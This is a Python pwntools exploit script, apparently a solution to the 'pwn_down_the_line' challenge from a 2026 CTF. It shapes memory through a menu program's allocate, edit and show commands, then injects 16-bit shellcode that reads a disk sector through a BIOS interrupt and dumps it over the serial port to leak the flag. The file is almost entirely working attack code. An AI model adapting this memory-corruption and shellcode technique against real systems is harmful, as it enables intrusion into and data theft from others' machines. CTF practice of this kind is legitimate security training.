#!/usr/bin/env python3

from pwn import *

context.arch = "i386"

source_dir = "~/CTF-writeups/ctf/TRX-CTF-2026/pwn_down_the_line/run.sh"
run_path = source_dir + "/run.sh"
gs = "continue"

def start():
    if args.GDB:
        return gdb.debug([run_path], cwd=source_dir, gdbscript=gs)
    return process([run_path], cwd=source_dir)

def allocate(r, size):
    r.sendafter(b"> ", b"1\r")
    r.sendafter(b"> ", str(size).encode() + b"\r")

def edit(r, index, data):
    r.sendafter(b"> ", b"2\r")
    r.sendafter(b"> ", str(index).encode() + b"\r")
    r.sendafter(b"> ", data)

def show(r, index, port):
    r.sendafter(b"> ", b"3\r")
    r.sendafter(b"> ", str(index).encode() + b"\r")
    r.sendafter(b"> ", str(port).encode() + b"\r")

r = start()
allocate(r, 0xc000 - 0x1000 - 1)
allocate(r, 0xfff)
allocate(r, 0xfffe - 0xd000)
allocate(r, 1)

edit(r, 3, pack(0x92, 16) * (0xca0 // 2))
show(r, 0, 0)

shellcode = asm('''
    .code16

    mov ax, 0
    mov es, ax
    mov bx, 0x1000

    mov cx, 2
    mov ax, 0x202
    dec ax
    xor dh, dh
    mov dl, 0x80
    int 0x13

    mov dx, 0x3f8
loop:
    mov al, [bx]
    out dx, al
    inc bx
    jmp loop
''')

payload = flat({
    0x20: shellcode,
    0x40: p64(0) * 2,
})
edit(r, 3, payload)

r.recvuntil(b"TRX{")
print(b"TRX{" + r.recvuntil(b"}"))
